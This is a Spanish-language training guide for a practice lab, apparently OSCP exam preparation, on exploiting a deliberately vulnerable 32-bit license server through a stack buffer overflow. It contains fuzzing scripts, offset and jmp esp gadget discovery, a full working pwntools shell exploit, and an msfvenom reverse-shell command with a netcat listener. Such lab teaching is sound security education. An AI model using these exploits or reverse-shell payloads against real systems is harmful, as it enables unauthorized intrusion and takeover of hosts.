# Guía 07 · Buffer Overflow (Stack, 32-bit)

Track B, independiente del resto. `bof01` (10.10.20.20:9999) expone el **"Acme License Server"**, vulnerable a un **stack buffer overflow** clásico. Aquí aprendes la metodología completa que la OSCP espera. El binario está compilado **sin protecciones** (no stack canary, pila ejecutable, sin PIE) — como los objetivos del examen.

> Herramientas en tu Kali: `gdb` (+gef), `pwntools`, `python3`. El código fuente vulnerable está en `machines/bof01/bofserver.c` para que lo estudies, y una copia del binario en `/srv/bofserver` dentro de bof01.

---

## Teoría en 30 segundos

La pila guarda, entre otras cosas, la **dirección de retorno** (EIP guardado) de cada función. Si escribes más datos de los que caben en un buffer local, sobrescribes esa dirección. Al hacer `ret`, la CPU salta a **donde tú digas** → control de ejecución (EIP).

Con la pila ejecutable (NX off) podemos poner nuestro **shellcode** en la pila y saltar a él. Como el binario **no** tiene ASLR-relevante en su código (no-PIE), usamos un gadget **`jmp esp`** del propio binario como trampolín: tras el `ret`, `esp` apunta justo a nuestro shellcode.

```
[ buffer .... relleno .... ][ EIP guardado ][ ...nuestro shellcode... ]
        544 bytes            4 bytes           esp apunta aquí
                             = addr(jmp esp)
```

---

## Metodología (los 6 pasos)

### Paso 0 — Interactuar con el servicio
```bash
nc 10.10.20.20 9999
# muestra un banner y pide "clave de licencia"
```

### Paso 1 — Fuzzing (encontrar que crashea)
Envía cantidades crecientes de "A" hasta que el servicio caiga:
```python
from pwn import *
for size in range(100, 2000, 100):
    try:
        r = remote("10.10.20.20", 9999); r.recv(timeout=1)
        r.send(b"A"*size); r.close()
        print(f"enviados {size} OK")
    except:
        print(f"posible crash sobre {size}"); break
```

### Paso 2 — Offset exacto (patrón cíclico)
Genera un patrón único y mira con qué valor se sobrescribe EIP. En este lab, analizando el binario bajo gdb (siguiendo el hijo del `fork`):
```bash
# patrón
python3 -c 'from pwn import *; print(cyclic(700).decode())'
```
Envías el patrón, el proceso hijo hace SIGSEGV y `EIP = 0x6661616c`. Calculas:
```bash
python3 -c 'from pwn import *; context.arch="i386"; print(cyclic_find(0x6661616c))'
# -> 544
```
**El offset a EIP es 544.**

> Cómo obtener EIP con gdb en un servicio que hace `fork`:
> ```bash
> ( sleep 3; python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9999));s.recv(1024);s.send(open("/tmp/pat","rb").read())' ) &
> gdb -q -batch -ex 'set follow-fork-mode child' -ex 'run' -ex 'info registers eip' /srv/bofserver
> ```

### Paso 3 — Confirmar el control de EIP
Envía `"A"*544 + "BBBB"` y verifica que `EIP = 0x42424242`. Si es así, controlas EIP.

### Paso 4 — Bad chars
Algunos bytes pueden romper el envío (según cómo lea la app). Envías los 256 bytes tras el offset y comparas en memoria con gdb para descartar los que se corrompen. En **este** servicio la entrada se lee con `recv()` en binario, así que **no hay bad chars** relevantes (ni siquiera `\x00`). En el examen, `\x00`, `\x0a` (`\n`) y `\x0d` (`\r`) son los sospechosos habituales.

### Paso 5 — Encontrar el trampolín `jmp esp`
Necesitas una dirección **estática** que contenga `jmp esp` (opcode `FF E4`). Como el binario es no-PIE, su `.text` tiene direcciones fijas:
```bash
objdump -d /srv/bofserver | grep -B1 'ff e4'
# 8049253:  ff e4   jmp *%esp
```
**Gadget `jmp esp` = `0x08049253`.** (Comprueba que la dirección no contenga bad chars.)

### Paso 6 — Shellcode y explotación
En el examen generarías el shellcode con msfvenom:
```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.20.5 LPORT=4444 -b '\x00\x0a\x0d' -f py
```
Aquí usamos **pwntools** (no necesita Metasploit). Como el servicio hace `fork` y el socket del cliente queda en el **fd 4** del hijo, un shellcode `dup2(4,0/1/2)+execve("/bin/sh")` nos da la shell **por la misma conexión**.

---

## Exploit final (funciona contra bof01)

```python
#!/usr/bin/env python3
from pwn import *
context.arch = "i386"

offset  = 544
jmp_esp = 0x08049253                      # gadget del binario (no-PIE)
nops    = b"\x90" * 16                     # colchón de NOPs
shell   = asm(shellcraft.i386.linux.dupsh(4))   # dup2(4,0/1/2)+execve(/bin/sh)

payload = b"A"*offset + p32(jmp_esp) + nops + shell

r = remote("10.10.20.20", 9999)
r.recv(timeout=2)                          # banner
r.send(payload)
time.sleep(1)
r.clean(1)                                 # descarta "Procesando licencia..."
r.interactive()                            # ¡shell!
```
Ejecuta y tendrás shell como `bofsvc`:
```
$ id
uid=1001(bofsvc) ...
$ cat /flag.txt
FLAG-BOF01{...}
```

### Variante con reverse shell (estilo examen)
Si prefieres una reverse shell clásica (msfvenom):
```python
# shell = <bytes de msfvenom shell_reverse_tcp>
payload = b"A"*544 + p32(0x08049253) + b"\x90"*16 + shell
# y en tu Kali:  nc -lvnp 4444
```

---

## Errores típicos
- **Olvidar el NOP sled** o calcular mal el offset → EIP correcto pero el shellcode no arranca.
- **Bad chars** no filtrados → el shellcode se corrompe (en el examen: prueba siempre `\x00\x0a\x0d`).
- **Dirección `jmp esp` con bad chars** → elige otro gadget.
- No tener en cuenta el **fork** al depurar con gdb (`set follow-fork-mode child`).

---

## Para Windows (contexto OSCP)
La metodología es idéntica; cambian las herramientas: **Immunity Debugger + mona.py** (`!mona pattern_create`, `!mona findmsp`, `!mona jmp -r esp`, `!mona compare` para bad chars) y shellcode `windows/shell_reverse_tcp`. Los 6 pasos son los mismos.

➡️ Repasa todo en el [Cheatsheet](08-cheatsheet.md) o comprueba tus soluciones en el [Walkthrough](../solutions/walkthrough.md).
